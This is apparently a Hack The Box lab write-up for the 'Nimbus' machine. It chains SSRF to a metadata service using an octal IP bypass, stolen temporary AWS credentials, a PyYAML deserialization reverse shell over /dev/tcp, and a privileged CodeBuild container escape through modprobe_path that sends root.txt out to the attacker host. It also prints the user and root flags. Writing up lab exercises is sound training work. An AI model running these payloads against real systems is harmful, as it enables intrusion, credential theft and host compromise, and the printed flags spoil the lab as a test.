# HTB Nimbus write-up

Target: 10.129.130.108
Hostnames: nimbus.htb, aws.nimbus.htb
Attack chain: SSRF → temporary AWS credentials → SQS worker RCE → Floci AWS root → privileged CodeBuild → modprobe host escape

The commands below use my VPN address, 10.10.14.74. Replace it with your own VPN address if you repeat the steps.

## 1. Enumerate the web application

The target exposed SSH and HTTP. The web app identified itself as Nimbus 1.4.2, and its health endpoint showed that the queue, scheduler, and storage services used aws.nimbus.htb.

curl -s http://nimbus.htb/api/v1/health

The /jobs page had a preview form that fetched a submitted URL. That provided an SSRF path to the instance metadata service.

## 2. Use SSRF to read the web role credentials

The app blocked the usual metadata IP representation. An octal representation reached the same address:

169.254.169.254
0251.0376.0251.0376

The preview endpoint also checked that the submitted URL looked like YAML. Putting test.yaml in the query string satisfied that check:

curl -sS -X POST http://nimbus.htb/jobs/preview \
  --data-urlencode 'url=http://0251.0376.0251.0376/latest/meta-data/iam/security-credentials/?x=test.yaml'

The response identified the role as nimbus-web-role. Requesting the role’s credentials returned temporary access key, secret key, session token, and expiration values:

curl -sS -X POST http://nimbus.htb/jobs/preview \
  --data-urlencode 'url=http://0251.0376.0251.0376/latest/meta-data/iam/security-credentials/nimbus-web-role?x=test.yaml'

I used those credentials with aws.nimbus.htb. The web role could list queues and send messages, but could not receive messages or read the worker’s S3 source.

## 3. Exploit the unsafe YAML worker

The queue list revealed:

http://floci:4566/847219365028/nimbus-jobs

The worker source in the artifacts bucket used unsafe PyYAML loading:

job = yaml.load(body, Loader=yaml.Loader)

I started a listener on the VPN host:

nc -lvnp 9002

Then sent a YAML payload that made the worker open a reverse shell. With the metadata credentials exported in the current shell, the AWS CLI command was:

aws --region us-east-1 \
  --endpoint-url http://aws.nimbus.htb \
  sqs send-message \
  --queue-url 'http://aws.nimbus.htb/847219365028/nimbus-jobs' \
  --message-body '!!python/object/apply:os.system ["bash -c '\''bash -i >& /dev/tcp/10.10.14.74/9002 0>&1'\''"]'

The callback landed as worker inside the container. I verified the user flag there:

cat /home/worker/user.txt

User flag: cfdc4edbc9911739e2f7e3311f4cc816

## 4. Confirm Floci AWS root from the worker

The worker’s AWS credentials were different from the web role’s temporary credentials. The worker could reach Floci directly at 172.18.0.2:4566; dummy credentials were sufficient for this local endpoint:

export AWS_ACCESS_KEY_ID=x
export AWS_SECRET_ACCESS_KEY=x
export AWS_DEFAULT_REGION=us-east-1
export AWS_ENDPOINT_URL=http://172.18.0.2:4566
export AWS_PAGER=''

aws sts get-caller-identity

The returned identity was arn:aws:iam::847219365028:root. This was AWS emulator root access, not Linux root.

## 5. Create the CodeBuild service role

CodeBuild needed a service role. I created the role at the path used by the project:

cat >/tmp/trust-codebuild.json <<'EOF'
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": {"Service": "codebuild.amazonaws.com"},
    "Action": "sts:AssumeRole"
  }]
}
EOF

aws iam create-role \
  --path /service-role/ \
  --role-name codebuild \
  --assume-role-policy-document file:///tmp/trust-codebuild.json

The project used:

arn:aws:iam::847219365028:role/service-role/codebuild

## 6. Escape the privileged CodeBuild container

The useful environment override was BASH_FUNC_id%%. Bash imports this function, which makes the startup id check report root. The privileged build then used the host kernel’s modprobe setting to run a script from the container’s overlay upper directory.

Start a listener for the root flag:

nc -lvnp 9073

Create the project definition from inside the worker container. Using Python to produce the JSON keeps the newlines in the buildspec intact:

cat >/tmp/mkmod.py <<'PY'
import json

buildspec = '''version: 0.2
phases:
  build:
    commands:
      - id
      - cat /proc/self/status | grep Cap
      - |
        cat > /tmp/payload.sh <<'EOF'
        #!/bin/bash
        cat /root/root.txt > /dev/tcp/10.10.14.74/9073
        EOF
      - chmod +x /tmp/payload.sh
      - |
        upper=$(sed -n 's/.*upperdir=\\([^,]*\\).*/\\1/p' /proc/mounts | head -1)
        echo "$upper/tmp/payload.sh" > /proc/sys/kernel/modprobe
      - printf '\\xff\\xff\\xff\\xff' > /tmp/x
      - chmod +x /tmp/x
      - /tmp/x || true
'''

project = {
    "name": "nimbus-exploit",
    "source": {
        "type": "NO_SOURCE",
        "buildspec": buildspec
    },
    "artifacts": {
        "type": "NO_ARTIFACTS"
    },
    "environment": {
        "type": "LINUX_CONTAINER",
        "image": "floci/floci:latest",
        "computeType": "BUILD_GENERAL1_SMALL",
        "privilegedMode": True,
        "environmentVariables": [{
            "name": "BASH_FUNC_id%%",
            "value": '() { echo "uid=0(root) gid=0(root) groups=0(root)"; }',
            "type": "PLAINTEXT"
        }]
    },
    "serviceRole": "arn:aws:iam::847219365028:role/service-role/codebuild",
    "logsConfig": {
        "cloudWatchLogs": {
            "status": "ENABLED",
            "groupName": "/aws/codebuild/nimbus-exploit",
            "streamName": "build"
        }
    }
}

with open("/tmp/nimbus-exploit.json", "w") as f:
    json.dump(project, f)
PY

python3 /tmp/mkmod.py
aws codebuild create-project \
  --cli-input-json file:///tmp/nimbus-exploit.json
aws codebuild start-build --project-name nimbus-exploit

The build creates a script in /tmp, finds the overlay upperdir path visible to the host, and sets /proc/sys/kernel/modprobe to that script. Running a file with an unknown format triggers the kernel’s module handler, which runs the script as host root.

The listener received the root flag from the target. The build also reported SUCCEEDED.

Root flag: 4688a3d92081538876671bce2e03f90f

## Results

| User | Root |
|---|---|
| cfdc4edbc9911739e2f7e3311f4cc816 | 4688a3d92081538876671bce2e03f90f |
